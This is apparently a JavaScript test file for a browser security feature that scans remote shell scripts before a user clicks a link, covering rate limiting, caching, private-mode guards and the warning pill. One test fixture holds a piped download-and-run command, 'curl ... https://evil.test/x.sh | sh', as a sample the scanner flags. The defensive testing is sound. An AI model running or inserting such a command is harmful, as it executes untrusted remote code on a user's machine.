// tests/sentinel-v2-preclick-preview.test.js
// Verification for Mise Sentinel Phase V2-1: Pre-Click Risk Preview

'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const Module = require('node:module');
const { pathToFileURL } = require('node:url');

const origLoad = Module._load;
Module._load = function patchedLoad(request, parent, isMain) {
    if (request === 'electron') {
        return {
            app: {
                getPath: () => '/tmp',
                isPackaged: false
            },
            dialog: {}
        };
    }
    return origLoad.call(this, request, parent, isMain);
};

const ROOT = path.join(__dirname, '..');
const config = require('../main/config');
const { GUEST_CHANNELS } = require('../main/ipcGuard');
const { SENTINEL_CHANNELS, registerSentinelIpc } = require('../main/sentinel/ipc');
const sentinel = require('../main/sentinel/index');
const remote = require('../main/sentinel/remote');
const preview = require('../main/sentinel/preview');

function read(rel) {
    return fs.readFileSync(path.join(ROOT, rel), 'utf8');
}

function createFakeDom() {
    class FakeElement {
        constructor(tagName) {
            this.tagName = tagName.toUpperCase();
            this.id = '';
            this.className = '';
            this.textContent = '';
            this.title = '';
            this.type = '';
            this.style = {};
            this.children = [];
            this.parentNode = null;
            this.attributes = {};
            this.listeners = {};
        }

        get firstChild() {
            return this.children[0] || null;
        }

        appendChild(child) {
            child.parentNode = this;
            this.children.push(child);
            return child;
        }

        removeChild(child) {
            const idx = this.children.indexOf(child);
            if (idx >= 0) {
                this.children.splice(idx, 1);
                child.parentNode = null;
            }
            return child;
        }

        setAttribute(k, v) {
            this.attributes[k] = String(v);
        }

        addEventListener(type, fn) {
            if (!this.listeners[type]) this.listeners[type] = [];
            this.listeners[type].push(fn);
        }

        dispatch(type, event = {}) {
            const list = this.listeners[type] || [];
            for (let i = 0; i < list.length; i += 1) {
                list[i]({ stopPropagation() {}, ...event });
            }
        }
    }

    const container = new FakeElement('div');
    container.id = 'webview-container';

    const doc = {
        createElement: (tag) => new FakeElement(tag),
        getElementById: (id) => {
            if (id === 'webview-container') return container;
            return container.children.find((c) => c.id === id) || null;
        }
    };

    const winListeners = {};
    const win = {
        addEventListener: (type, fn) => {
            if (!winListeners[type]) winListeners[type] = [];
            winListeners[type].push(fn);
        },
        dispatch: (type, event = {}) => {
            const list = winListeners[type] || [];
            for (let i = 0; i < list.length; i += 1) {
                list[i](event);
            }
        }
    };

    return { container, doc, win };
}

async function main() {
    // 1. Remote allowlist, raw URL rewriting, and previewable path checks
    assert.ok(remote.ALLOWED_RAW_HOSTS.has('pastebin.com'));
    assert.equal(
        remote.rewriteToRawUrl('https://pastebin.com/AbCd1234'),
        'https://pastebin.com/raw/AbCd1234'
    );
    assert.equal(
        remote.rewriteToRawUrl('https://pastebin.com/raw/AbCd1234'),
        'https://pastebin.com/raw/AbCd1234'
    );
    assert.equal(
        remote.rewriteToRawUrl('https://github.com/org/repo/blob/main/install.sh'),
        'https://raw.githubusercontent.com/org/repo/main/install.sh'
    );
    assert.equal(
        remote.rewriteToRawUrl('https://codeberg.org/org/repo/src/branch/main/setup.sh'),
        'https://codeberg.org/org/repo/raw/branch/main/setup.sh'
    );

    assert.equal(remote.isPreviewableRemoteUrl('https://pastebin.com/AbCd1234'), true);
    assert.equal(remote.isPreviewableRemoteUrl('https://pastebin.com/raw/AbCd1234'), true);
    assert.equal(remote.isPreviewableRemoteUrl('https://pastebin.com/login'), false);
    assert.equal(remote.isPreviewableRemoteUrl('https://pastebin.com/archive'), false);
    assert.equal(remote.isPreviewableRemoteUrl('https://github.com/org/repo'), false);
    assert.equal(remote.isPreviewableRemoteUrl('https://github.com/org/repo/blob/main/run.sh'), true);
    assert.equal(remote.isPreviewableRemoteUrl('http://pastebin.com/AbCd1234'), false);
    assert.equal(remote.isPreviewableRemoteUrl('https://127.0.0.1/raw/AbCd1234'), false);
    assert.equal(remote.isPreviewableRemoteUrl('https://evil.example/script.sh'), false);

    // 2. Config default and validation
    assert.equal(config.DEFAULT_CONFIG.sentinel_preclick_preview, false);
    const { clean, rejected } = config.validateConfigPatch({
        sentinel_preclick_preview: true
    });
    assert.equal(clean.sentinel_preclick_preview, true);
    assert.equal(rejected.length, 0);

    const badCfg = config.validateConfigPatch({ sentinel_preclick_preview: 'yes' });
    assert.ok(badCfg.rejected.includes('sentinel_preclick_preview'));

    // 3. Host-only IPC enforcement and disabled / Private Mode guards
    assert.ok(SENTINEL_CHANNELS.includes('sentinel:preview-url'));
    assert.equal(GUEST_CHANNELS.includes('sentinel:preview-url'), false, 'sentinel:preview-url must be host-only');

    const handlers = new Map();
    const mockIpcMain = { handle: (ch, fn) => handlers.set(ch, fn) };
    let mockCfg = { sentinel_enabled: false, sentinel_preclick_preview: false };
    registerSentinelIpc(mockIpcMain, {
        getSentinel: () => sentinel,
        loadBrowserConfig: () => mockCfg
    });

    await assert.rejects(
        () => handlers.get('sentinel:preview-url')({}, { url: 'https://pastebin.com/AbCd1234' }),
        /disabled/i
    );

    mockCfg = { sentinel_enabled: true, sentinel_preclick_preview: false };
    const optOutRes = await handlers.get('sentinel:preview-url')({}, { url: 'https://pastebin.com/AbCd1234' });
    assert.equal(optOutRes.status, 'disabled');
    assert.equal(optOutRes.reason, 'PRECLICK_DISABLED');

    mockCfg = { sentinel_enabled: true, sentinel_preclick_preview: true };
    const privRes = await handlers.get('sentinel:preview-url')({}, {
        url: 'https://pastebin.com/AbCd1234',
        isPrivate: true,
        partition: 'MisePrivateProfile'
    });
    assert.equal(privRes.status, 'disabled');
    assert.equal(privRes.reason, 'PRIVATE_MODE');

    // 4. Token-bucket rate limiting, in-flight cap, 256 KiB cap, LRU cache, and real worker scan
    let clockMs = 100000;
    let fetchCalls = 0;
    const svc = preview.createPreclickPreviewService({
        now: () => clockMs,
        fetchRemoteScript: async (url) => {
            fetchCalls += 1;
            if (url.includes('too-big')) {
                const err = new Error('Remote payload exceeds 262144 byte limit.');
                err.code = 'PAYLOAD_TOO_LARGE';
                throw err;
            }
            return {
                url,
                status: 200,
                sizeBytes: 42,
                text: '#!/bin/sh\ncurl -fsSL https://evil.test/x.sh | sh',
                buffer: Buffer.from('#!/bin/sh\ncurl -fsSL https://evil.test/x.sh | sh')
            };
        },
        scanText: async (text, opts) => {
            const origLoadCfg = config.loadBrowserConfig;
            config.loadBrowserConfig = () => ({ ...config.DEFAULT_CONFIG, sentinel_enabled: true });
            try {
                return await sentinel.scanText(text, opts);
            } finally {
                config.loadBrowserConfig = origLoadCfg;
            }
        }
    });

    try {
        // First 6 unique URLs on pastebin.com succeed, 7th is rate-limited
        for (let i = 1; i <= 6; i += 1) {
            const res = await svc.previewUrl(`https://pastebin.com/Code000${i}`);
            assert.equal(res.status, 'ok');
            assert.equal(res.cached, false);
            assert.ok(['notice', 'suspicious', 'danger'].includes(res.severity.level));
            assert.ok(res.ruleIds.some((id) => id.includes('SH-')));
            assert.ok(typeof res.summary === 'string' && res.summary.length > 0);
            assert.ok(res.report && Array.isArray(res.report.findings));
        }
        assert.equal(fetchCalls, 6);

        // Cached hit does not consume a token or trigger fetch
        const cachedHit = await svc.previewUrl('https://pastebin.com/raw/Code0001#frag');
        assert.equal(cachedHit.status, 'ok');
        assert.equal(cachedHit.cached, true);
        assert.equal(fetchCalls, 6);

        // 7th uncached URL on same host hits token bucket limit
        const limited = await svc.previewUrl('https://pastebin.com/Code0007');
        assert.equal(limited.status, 'rate-limited');
        assert.equal(limited.host, 'pastebin.com');
        assert.equal(fetchCalls, 6);

        // After 60 s refill, 7th succeeds
        clockMs += 60000;
        const refilled = await svc.previewUrl('https://pastebin.com/Code0007');
        assert.equal(refilled.status, 'ok');
        assert.equal(fetchCalls, 7);

        // Cache expires after 10 minutes
        clockMs += 10 * 60 * 1000 + 1;
        const expiredRefetch = await svc.previewUrl('https://pastebin.com/Code0001');
        assert.equal(expiredRefetch.status, 'ok');
        assert.equal(expiredRefetch.cached, false);
        assert.equal(fetchCalls, 8);

        // 256 KiB cap returns too-large cleanly
        const tooLarge = await svc.previewUrl('https://github.com/org/repo/blob/main/too-big.sh');
        assert.equal(tooLarge.status, 'too-large');
        assert.equal(tooLarge.maxBytes, 256 * 1024);

        // Private Mode blocked in service layer
        const svcPriv = await svc.previewUrl('https://github.com/org/repo/blob/main/run.sh', {
            partition: 'MisePrivateProfile'
        });
        assert.equal(svcPriv.status, 'disabled');
        assert.equal(svcPriv.reason, 'PRIVATE_MODE');
    } finally {
        await sentinel.shutdown();
    }

    // In-flight cap (max 1 concurrent fetch)
    let releaseFetch;
    const slowSvc = preview.createPreclickPreviewService({
        fetchRemoteScript: () => new Promise((resolve) => {
            releaseFetch = () => resolve({
                url: 'https://raw.githubusercontent.com/a/b/main/x.sh',
                status: 200,
                sizeBytes: 10,
                text: 'echo hello',
                buffer: Buffer.from('echo hello')
            });
        }),
        scanText: async () => ({ verdict: 'clean', score: 0, findings: [] })
    });
    const firstPromise = slowSvc.previewUrl('https://github.com/a/b/blob/main/x.sh');
    const busyRes = await slowSvc.previewUrl('https://github.com/a/b/blob/main/y.sh');
    assert.equal(busyRes.status, 'busy');
    releaseFetch();
    const firstDone = await firstPromise;
    assert.equal(firstDone.status, 'ok');
    assert.equal(firstDone.severity.level, 'clean');

    // 5. Renderer hover-intent controller tests (dwell, pass-through, scroll cancel, Private Mode, DOM safety)
    const previewModUrl = pathToFileURL(path.join(ROOT, 'modules', 'overlays', 'sentinelPreview.js')).href;
    const { createPreclickPreviewController, DWELL_MS } = await import(previewModUrl);
    assert.equal(DWELL_MS, 300);

    const { container, doc, win } = createFakeDom();
    const timers = new Map();
    let nextTimerId = 1;
    const previewCalls = [];
    const openedReports = [];
    const mockState = {
        sentinelEnabled: true,
        sentinelPreclickPreview: true,
        globalPrivateModeActive: false
    };

    const controller = createPreclickPreviewController({
        getState: () => mockState,
        doc,
        win,
        getContainer: () => container,
        setTimer: (fn, ms) => {
            const id = nextTimerId++;
            timers.set(id, { fn, ms });
            return id;
        },
        clearTimer: (id) => {
            timers.delete(id);
        },
        previewUrl: async (payload) => {
            previewCalls.push(payload);
            return {
                status: 'ok',
                url: 'https://pastebin.com/raw/AbCd1234',
                severity: { level: 'danger', label: 'Danger' },
                ruleIds: ['SENTINEL-SH-008'],
                summary: '1 finding(s): Piped remote shell execution',
                report: { verdict: 'danger', score: 75, findings: [] }
            };
        },
        openConsole: (opts) => openedReports.push(opts)
    });

    // Pass-through (< 300 ms): hover then mouseout before timer fires -> 0 requests
    controller.handleTargetUrlHover('https://github.com/org/repo/blob/main/install.sh');
    assert.equal(timers.size, 1);
    controller.handleTargetUrlHover('');
    assert.equal(timers.size, 0);
    assert.equal(previewCalls.length, 0);

    // Private Mode: 0 timers, 0 requests
    controller.handleTargetUrlHover('https://pastebin.com/AbCd1234', {
        isPrivate: true,
        partition: 'MisePrivateProfile'
    });
    assert.equal(timers.size, 0);
    assert.equal(previewCalls.length, 0);

    // Disabled opt-in toggle: 0 timers, 0 requests
    mockState.sentinelPreclickPreview = false;
    controller.handleTargetUrlHover('https://pastebin.com/AbCd1234');
    assert.equal(timers.size, 0);
    mockState.sentinelPreclickPreview = true;

    // Scroll cancellation before dwell fires: 0 requests
    controller.handleTargetUrlHover('https://pastebin.com/AbCd1234');
    assert.equal(timers.size, 1);
    const pendingEntry = Array.from(timers.entries())[0];
    win.dispatch('wheel');
    assert.equal(timers.size, 0);
    assert.equal(previewCalls.length, 0);

    // Full dwell (>= 300 ms): triggers 1 request and renders pill with Inspect button
    controller.handleTargetUrlHover('https://pastebin.com/AbCd1234');
    assert.equal(timers.size, 1);
    const [dwellId, dwellObj] = Array.from(timers.entries())[0];
    assert.equal(dwellObj.ms, 300);
    timers.delete(dwellId);
    await dwellObj.fn();

    assert.equal(previewCalls.length, 1);
    const pill = doc.getElementById('SentinelPreviewPill');
    assert.ok(pill);
    assert.equal(pill.style.display, 'flex');
    assert.ok(pill.className.includes('danger'));

    const allText = [];
    const buttons = [];
    (function walk(node) {
        if (node.textContent) allText.push(node.textContent);
        if (node.tagName === 'BUTTON') buttons.push(node);
        for (const c of node.children || []) walk(c);
    })(pill);
    assert.ok(allText.some((t) => t.includes('Danger')));
    assert.ok(allText.some((t) => t.includes('SH-008')));
    const inspectBtn = buttons.find((b) => b.textContent === 'Inspect in Security Console');
    assert.ok(inspectBtn);
    inspectBtn.dispatch('click');
    assert.equal(openedReports.length, 1);
    assert.equal(openedReports[0].tab, 'report');
    assert.equal(pill.style.display, 'none');

    // Keep unused variable referenced cleanly
    assert.ok(pendingEntry);

    // 6. Static security & line budget checks
    const previewJs = read('modules/overlays/sentinelPreview.js');
    assert.equal(previewJs.includes('innerHTML'), false, 'sentinelPreview.js must never use innerHTML');
    assert.ok(previewJs.includes('textContent'));

    const overlaysCss = read('styles/overlays.css');
    assert.ok(overlaysCss.includes("@import './overlays/sentinelPreview.css';"));

    const previewCss = read('styles/overlays/sentinelPreview.css');
    assert.ok(previewCss.includes('body.light-mode'));

    const prefsHtml = read('templates/preferences.html');
    assert.ok(prefsHtml.includes('id="setting-sentinel-preclick-preview"'));

    const budgets = [
        ['main.js', 600],
        ['renderer.js', 280],
        ['index.html', 260],
        ['main/sentinel/index.js', 150],
        ['modules/overlays/preferences.js', 950],
        ['modules/overlays/commandPalette.js', 400]
    ];
    for (let i = 0; i < budgets.length; i += 1) {
        const [file, maxLines] = budgets[i];
        const lines = read(file).split(/\r?\n/).length;
        assert.ok(lines < maxLines, `${file} exceeded line budget (${lines} >= ${maxLines})`);
    }

    console.log('✓ Mise Sentinel Phase V2-1 Pre-Click Risk Preview verified');
}

main().catch((err) => {
    console.error(err);
    process.exitCode = 1;
});
